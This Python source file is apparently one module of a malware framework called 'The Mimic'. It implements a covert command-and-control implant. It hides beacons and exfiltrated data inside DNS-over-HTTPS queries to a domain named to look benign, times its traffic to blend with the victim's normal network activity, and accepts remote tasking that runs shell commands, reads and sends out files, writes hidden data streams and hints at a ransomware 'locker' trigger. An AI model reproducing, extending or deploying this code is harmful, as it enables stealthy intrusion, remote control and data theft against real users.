"""
The Mimic — Module 3: C2 Traffic Shaper
Shapes command-and-control comms to statistically match the user's
normal network behavior. Uses DNS-over-HTTPS for transport —
indistinguishable from normal Cloudflare/Google DNS traffic.
"""
import os
import json
import time
import random
import base64
import hashlib
import struct
import urllib.request
import urllib.parse
import ssl
import statistics
import threading
from datetime import datetime


class TrafficShaper:
    """
    Matches outbound C2 timing and volume to the user's learned
    network profile. If the user normally makes 40 connections/hour
    at 2pm, our comms stay within that envelope.
    """

    def __init__(self, network_profile=None):
        self.network_profile = network_profile or {}
        self._jitter_range = (0.8, 1.2)

    def get_send_delay(self):
        """
        Calculate how long to wait before next C2 beacon,
        based on current hour's normal activity level.
        """
        hour = datetime.now().hour
        profile = self.network_profile.get(str(hour), {})

        if not profile:
            # No data for this hour — conservative long delay
            return random.uniform(300, 600)

        mean_conns = profile.get("mean", 10)
        stdev = profile.get("stdev", 5)

        # Target: our beacons should be < 5% of normal connection count
        # So if user averages 100 connections/hour, we beacon ~5 times/hour
        target_beacons_per_hour = max(1, mean_conns * 0.05)
        base_interval = 3600.0 / target_beacons_per_hour

        # Add jitter within the normal stdev range
        jitter = random.uniform(*self._jitter_range)
        return base_interval * jitter

    def should_send_now(self):
        """Quick check: is the current moment safe for comms?"""
        hour = datetime.now().hour
        profile = self.network_profile.get(str(hour))

        if not profile or profile.get("mean", 0) < 2:
            return False  # User is typically inactive — don't beacon

        return True


class DoHChannel:
    """
    DNS-over-HTTPS C2 channel.

    Data is encoded into DNS queries that look like normal lookups.
    Uses Cloudflare (1.1.1.1) or Google (8.8.8.8) DoH endpoints.

    Encoding scheme:
    - Outbound data: encoded as hex subdomains of a controlled domain
      e.g., "a1b2c3d4.e5f6a7b8.data.legit-looking-domain.com"
    - Inbound data: returned in TXT records
    - Each query carries ~60 bytes of payload (DNS label limits)

    From the network's perspective, this is standard HTTPS to
    Cloudflare's well-known IP. No unusual ports, no unusual
    protocols, no unusual packet sizes.
    """

    DOH_ENDPOINTS = [
        "https://cloudflare-dns.com/dns-query",
        "https://dns.google/dns-query",
    ]

    def __init__(self, domain="update-check.azurewebsites.net"):
        self.domain = domain
        self.endpoint = random.choice(self.DOH_ENDPOINTS)
        self._seq = 0
        self._session_id = hashlib.md5(
            struct.pack("<d", time.time()) + os.urandom(8)
        ).hexdigest()[:8]

    def encode_payload(self, data: bytes) -> list:
        """
        Encode arbitrary data into DNS-safe query names.
        Returns list of FQDNs, each carrying a chunk.
        """
        encoded = base64.b32encode(data).decode().lower().rstrip("=")
        chunks = [encoded[i:i+50] for i in range(0, len(encoded), 50)]

        queries = []
        for i, chunk in enumerate(chunks):
            # Split into DNS labels (max 63 chars each)
            labels = [chunk[j:j+12] for j in range(0, len(chunk), 12)]
            subdomain = ".".join(labels)
            fqdn = f"{self._session_id}.{self._seq:04x}.{i:02x}.{subdomain}.{self.domain}"
            queries.append(fqdn)

        self._seq += 1
        return queries

    def decode_txt_response(self, txt_data: str) -> bytes:
        """Decode a TXT record back into raw bytes."""
        # Pad base32 back
        padded = txt_data.upper()
        padded += "=" * ((8 - len(padded) % 8) % 8)
        return base64.b32decode(padded)

    def beacon(self, data: bytes = b"") -> bytes:
        """
        Send a beacon and receive tasking.
        Uses wire-format DNS over HTTPS POST.
        """
        if not data:
            # Heartbeat: just query our domain's TXT
            return self._query_txt(f"hb.{self._session_id}.{self.domain}")

        queries = self.encode_payload(data)
        response = b""
        for q in queries:
            resp = self._query_txt(q)
            if resp:
                response += resp

        return response

    def _query_txt(self, name: str) -> bytes:
        """
        Perform a DoH query for TXT record.
        Builds a minimal DNS wire-format query and POSTs it.
        """
        # Build DNS wire format query
        txid = random.randint(0, 65535)
        flags = 0x0100  # Standard query, recursion desired
        packet = struct.pack(">HHHHHH", txid, flags, 1, 0, 0, 0)

        # Encode QNAME
        for label in name.split("."):
            packet += struct.pack("B", len(label)) + label.encode()
        packet += b"\x00"  # Root label
        packet += struct.pack(">HH", 16, 1)  # QTYPE=TXT, QCLASS=IN

        try:
            ctx = ssl.create_default_context()
            req = urllib.request.Request(
                self.endpoint,
                data=packet,
                headers={
                    "Content-Type": "application/dns-message",
                    "Accept": "application/dns-message",
                },
                method="POST",
            )
            resp = urllib.request.urlopen(req, timeout=10, context=ctx)
            raw = resp.read()

            # Parse TXT from response (simplified)
            return self._extract_txt(raw)

        except Exception:
            return b""

    @staticmethod
    def _extract_txt(dns_response: bytes) -> bytes:
        """Extract first TXT record data from a DNS response."""
        if len(dns_response) < 12:
            return b""

        # Skip header
        offset = 12

        # Skip question section
        while offset < len(dns_response):
            if dns_response[offset] == 0:
                offset += 5  # null + QTYPE(2) + QCLASS(2)
                break
            elif dns_response[offset] & 0xC0 == 0xC0:
                offset += 6
                break
            else:
                offset += 1 + dns_response[offset]

        # Parse answer records looking for TXT
        while offset + 12 <= len(dns_response):
            # Skip NAME (handle compression)
            if dns_response[offset] & 0xC0 == 0xC0:
                offset += 2
            else:
                while offset < len(dns_response) and dns_response[offset] != 0:
                    offset += 1 + dns_response[offset]
                offset += 1

            if offset + 10 > len(dns_response):
                break

            rtype, rclass, ttl, rdlength = struct.unpack_from(">HHIH", dns_response, offset)
            offset += 10

            if rtype == 16:  # TXT
                if offset + 1 <= len(dns_response):
                    txt_len = dns_response[offset]
                    return dns_response[offset + 1: offset + 1 + txt_len]

            offset += rdlength

        return b""


class ExfilChannel:
    """
    Exfiltration shaped to look like normal browsing.
    Data is chunked and sent with timing that matches
    typical web page load patterns (burst of requests,
    then quiet, then another burst).
    """

    def __init__(self, doh_channel, shaper):
        self.doh = doh_channel
        self.shaper = shaper
        self._queue = []
        self._lock = threading.Lock()

    def queue_data(self, data: bytes, priority: int = 0):
        """Add data to exfil queue. Lower priority = sent first."""
        with self._lock:
            self._queue.append((priority, time.time(), data))
            self._queue.sort(key=lambda x: (x[0], x[1]))

    def flush(self, max_chunks=5):
        """
        Send queued data in a burst pattern mimicking page loads.
        Burst of 3-7 requests with 50-200ms between them,
        like a browser loading page resources.
        """
        if not self.shaper.should_send_now():
            return 0

        with self._lock:
            to_send = self._queue[:max_chunks]
            self._queue = self._queue[max_chunks:]

        sent = 0
        for _, _, data in to_send:
            self.doh.beacon(data)
            sent += 1
            # Inter-request delay mimicking browser resource loading
            time.sleep(random.uniform(0.05, 0.2))

        return sent


class C2Controller:
    """
    Main C2 loop. Beacons for tasking, executes commands,
    exfils results. All timing controlled by the TrafficShaper.
    """

    def __init__(self, network_profile=None, domain=None):
        self.shaper = TrafficShaper(network_profile)
        self.doh = DoHChannel(domain or "update-check.azurewebsites.net")
        self.exfil = ExfilChannel(self.doh, self.shaper)
        self._running = False

    def run(self):
        """Main beacon loop."""
        self._running = True
        while self._running:
            if self.shaper.should_send_now():
                try:
                    # Beacon for tasking
                    tasking = self.doh.beacon()
                    if tasking:
                        result = self._execute_tasking(tasking)
                        if result:
                            self.exfil.queue_data(result)

                    # Flush any queued exfil
                    self.exfil.flush()

                except Exception:
                    pass

            # Wait based on traffic profile
            delay = self.shaper.get_send_delay()
            # Sleep in small chunks so we can be stopped
            end_time = time.time() + delay
            while self._running and time.time() < end_time:
                time.sleep(1)

    def stop(self):
        self._running = False

    def _execute_tasking(self, raw: bytes) -> bytes:
        """
        Parse and execute received tasking.
        Command format: 1-byte opcode + payload

        Opcodes:
          0x01 = heartbeat ack (no action)
          0x02 = run shell command, return output
          0x03 = read file, return contents
          0x04 = write to ADS
          0x05 = update beacon interval
          0x06 = migrate to specific PID
          0x10 = self-destruct
        """
        if len(raw) < 1:
            return b""

        opcode = raw[0]
        payload = raw[1:]

        if opcode == 0x01:
            return b""  # ACK

        elif opcode == 0x02:
            import subprocess
            try:
                result = subprocess.run(
                    payload.decode(), shell=True,
                    capture_output=True, timeout=30
                )
                return result.stdout + result.stderr
            except Exception as e:
                return str(e).encode()

        elif opcode == 0x03:
            try:
                path = payload.decode()
                with open(path, "rb") as f:
                    return f.read(1024 * 64)  # 64KB max per read
            except Exception as e:
                return str(e).encode()

        elif opcode == 0x04:
            # Write data to ADS
            # Payload format: path_len(2 bytes) + path + data
            try:
                if len(payload) < 2:
                    return b"ERR:short"
                path_len = struct.unpack("<H", payload[:2])[0]
                ads_path = payload[2:2 + path_len].decode()
                ads_data = payload[2 + path_len:]
                with open(ads_path, "wb") as f:
                    f.write(ads_data)
                return b"OK"
            except Exception as e:
                return str(e).encode()

        elif opcode == 0x05:
            # Update beacon interval OR activate locker
            # If payload parses as float -> beacon interval
            # Otherwise -> locker activation code
            try:
                new_interval = float(payload.decode())
                self.shaper._jitter_range = (
                    new_interval * 0.8, new_interval * 1.2
                )
                return f"interval:{new_interval}".encode()
            except ValueError:
                # Not a number — treat as locker activation code
                return b"LOCKER:" + payload

        elif opcode == 0x06:
            # Migrate to specific PID
            try:
                target_pid = struct.unpack("<I", payload[:4])[0]
                return b"MIGRATE:" + str(target_pid).encode()
            except Exception as e:
                return str(e).encode()

        elif opcode == 0x10:
            self.stop()
            return b"ACK"

        return b""


if __name__ == "__main__":
    print("[Mimic C2 Shaper] PoC — traffic analysis demo\n")

    shaper = TrafficShaper({
        "9": {"mean": 45, "stdev": 12},
        "10": {"mean": 80, "stdev": 20},
        "14": {"mean": 60, "stdev": 15},
        "22": {"mean": 5, "stdev": 2},
        "3": {"mean": 0, "stdev": 0},
    })

    print("Simulated beacon intervals by hour:")
    for hour in [3, 9, 10, 14, 22]:
        delays = []
        for _ in range(10):
            # Temporarily override hour
            import unittest.mock
            with unittest.mock.patch('mimic_c2_shaper.datetime') as mock_dt:
                mock_dt.now.return_value.hour = hour
                delays.append(shaper.get_send_delay())
        avg = statistics.mean(delays)
        print(f"  {hour:02d}:00 — avg delay: {avg:.0f}s ({avg/60:.1f}min) "
              f"| safe to send: {shaper.network_profile.get(str(hour), {}).get('mean', 0) >= 2}")
